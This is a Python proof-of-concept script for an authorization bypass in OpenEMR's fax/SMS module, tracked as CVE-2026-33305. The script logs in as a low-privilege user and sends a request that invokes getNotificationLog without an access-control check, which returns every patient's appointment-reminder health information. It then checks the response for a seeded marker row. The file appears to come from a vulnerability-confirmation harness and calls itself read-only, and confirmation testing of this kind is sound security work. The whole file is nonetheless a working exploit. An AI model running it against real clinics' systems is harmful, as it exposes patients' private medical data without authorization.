#!/usr/bin/env python3
"""
CVE-2026-33305 - OpenEMR < 8.0.0.2 oe-module-faxsms getNotificationLog authz bypass
(read/confirm only)

AppDispatch::dispatchActions() calls the user-chosen _ACTION_COMMAND directly on the fax
controller with no ACL check (the ACL/authenticate step is skipped for direct method
routing). getNotificationLog() runs "SELECT * FROM notification_log WHERE dSentDateTime
BETWEEN ..." and returns patient_info (PHI). Any authenticated user can read every
patient's appointment-reminder PHI.

Tested as the LOW-PRIV user via the SMS vendor route (type=sms -> TwilioSMSClient, whose
getNotificationLog iterates all rows). Confirm (read-only): the Stage-0 seeded PHI row
'AMNDRPHIx7' is returned. No data modified.

Canonical AMENDER interface: --target --user --password --site --probe-file
Exit: 0 confirmed, 2 not confirmed, 3 env/connection error.
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    from _amender_lib import session_login
    import requests
except ImportError:
    sys.exit(3)

ENDPOINT = "/interface/modules/custom_modules/oe-module-faxsms/index.php"
MARKER = "AMNDRPHIx7"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", dest="probe_file", default="")
    args, _ = ap.parse_known_args()

    base = args.target.rstrip("/")
    sess = session_login(base, args.site, args.user, args.password)
    if sess is None:
        print("[-] Login failed - check credentials/site.")
        return 2
    try:
        r = sess.get(base + ENDPOINT, params={
            "site": args.site, "type": "sms", "_ACTION_COMMAND": "getNotificationLog",
            "datefrom": "2000-01-01", "dateto": "2100-01-01"}, timeout=20, verify=False)
        body = r.text
    except requests.RequestException as e:
        print("[-] Connection error: %s" % e)
        return 3

    if "session timeout" in body or "login_screen.php" in body:
        print("[-] Session not valid on module endpoint.")
        return 2
    if MARKER in body:
        print("[+] CVE-2026-33305 CONFIRMED - getNotificationLog discloses PHI with no ACL check.")
        print("[+] Low-priv user '%s' read another patient's reminder PHI:" % args.user)
        idx = body.find(MARKER)
        print(body[max(0, idx - 60):idx + 80])
        return 0
    print("[-] Not confirmed; marker not present (seed missing?). head=%r" % body[:160])
    return 2


if __name__ == "__main__":
    sys.exit(main())
